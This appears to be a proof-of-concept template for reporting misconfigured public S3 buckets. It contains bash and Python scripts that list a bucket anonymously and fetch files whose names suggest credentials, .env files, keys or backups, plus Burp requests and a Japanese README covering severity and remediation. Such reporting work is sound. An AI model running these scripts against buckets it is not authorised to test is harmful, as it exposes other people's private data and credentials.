---
type: s3_public_bucket
---

# S3 Public Bucket PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
# Vulnerability: S3 bucket {BUCKET} allows anonymous {ANON_OPS}
set -euo pipefail

BUCKET="{BUCKET}"
REGION="${REGION:-us-east-1}"
ENDPOINT="https://${BUCKET}.s3.${REGION}.amazonaws.com"

echo "=== Step 1: Anonymous list ==="
curl -sS "${ENDPOINT}/" | head -c 2000
echo ""

echo "=== Step 2: aws-cli unsigned list ==="
aws s3 ls "s3://${BUCKET}" --no-sign-request | head -50 || true

echo "=== Step 3: Anonymous read of a sensitive-looking key (if listing showed any) ==="
SENSITIVE_KEY="${SENSITIVE_KEY:-{SENSITIVE_KEY}}"
if [[ -n "${SENSITIVE_KEY}" ]]; then
  STATUS=$(curl -sS -o "/tmp/${SENSITIVE_KEY##*/}" -w '%{http_code}' \
    "${ENDPOINT}/${SENSITIVE_KEY}")
  echo "GET ${SENSITIVE_KEY} → HTTP ${STATUS}"
fi

echo "=== Verification ==="
test -s "/tmp/${SENSITIVE_KEY##*/}" && \
  echo "[VULNERABLE] anonymous read succeeded; size=$(wc -c < "/tmp/${SENSITIVE_KEY##*/}") bytes" || \
  echo "[CHECK] inspect listing output above"
```

## poc.py

```python
#!/usr/bin/env python3
"""
{TITLE}
Generated: {TIMESTAMP}

Anonymous S3 enumeration + read.
"""
import sys
import xml.etree.ElementTree as ET
from urllib.request import urlopen
from urllib.error import HTTPError

BUCKET = "{BUCKET}"
REGION = "us-east-1"
ENDPOINT = f"https://{BUCKET}.s3.{REGION}.amazonaws.com"
SENSITIVE_HINTS = ("backup", "config", ".env", "credentials", "private", ".sql", ".key")


def main():
    try:
        with urlopen(f"{ENDPOINT}/") as r:
            body = r.read().decode(errors="replace")
    except HTTPError as e:
        print(f"[REFUTED] HTTP {e.code} from list")
        return 1

    if "<ListBucketResult" not in body:
        print("[INCONCLUSIVE] non-list response")
        print(body[:500])
        return 2

    ns = {"s3": "http://s3.amazonaws.com/doc/2006-03-01/"}
    root = ET.fromstring(body)
    keys = [c.findtext("s3:Key", default="", namespaces=ns) for c in root.findall("s3:Contents", ns)]
    print(f"[VULNERABLE] anonymous list returned {len(keys)} object(s)")

    sensitive = [k for k in keys if any(h in k.lower() for h in SENSITIVE_HINTS)]
    print(f"  sensitive-looking keys: {len(sensitive)}")
    for k in sensitive[:5]:
        print(f"  - {k}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

## burp.xml

S3 endpoint は通常 HTTP(S) — Burp Repeater で読み込み可能。
`burp.xml` には以下 3 リクエストを含める:
1. `GET https://{BUCKET}.s3.amazonaws.com/`
2. `GET https://{BUCKET}.s3.amazonaws.com/?prefix=backup/`
3. `GET https://{BUCKET}.s3.amazonaws.com/{SENSITIVE_KEY}`

## README.md

```markdown
# {TITLE}

## Summary
S3 bucket `{BUCKET}` が認証なしで {ANON_OPS} を許可しており、機密データが
匿名でアクセス可能。

## Severity
HIGH ({SENSITIVE_KEY} 該当ファイルの内容次第で CRITICAL)

## Affected
- Bucket: {BUCKET}
- Region: {REGION}
- Demonstrated key (redacted): {SENSITIVE_KEY}

## Reproduction
1. `bash poc.sh` を実行
2. ListBucketResult XML が `<Contents>` を含むこと
3. 個別 object GET が HTTP 200 で内容を返すこと

## Evidence
- `evidence/listing.xml` — 匿名 list 出力
- `evidence/{SENSITIVE_KEY##*/}` — 取得したファイル先頭 (PII は redact 済み)

## Impact
- PII / 認証情報 / DB バックアップ等の匿名漏洩
- (write 許可時) サプライチェーン汚染、JS 改ざん経由の XSS

## Remediation
1. **Account-level Block Public Access (BPA) 4 設定を全て有効化**
   ```
   aws s3api put-public-access-block --account-id <id> \
     --public-access-block-configuration \
     "BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true"
   ```
2. Bucket policy で `aws:PrincipalOrgID` / `aws:SourceVpc` 等の条件を追加
3. ACL を private に: `aws s3api put-bucket-acl --bucket {BUCKET} --acl private`
4. **CloudTrail Data Events** を有効化し、anonymous GetObject を SIEM で検知
5. Macie で機密データの自動分類 + 公開バケット警告

## References
- AWS Security Best Practices for S3
- ATT&CK: T1530 (Data from Cloud Storage Object)
```
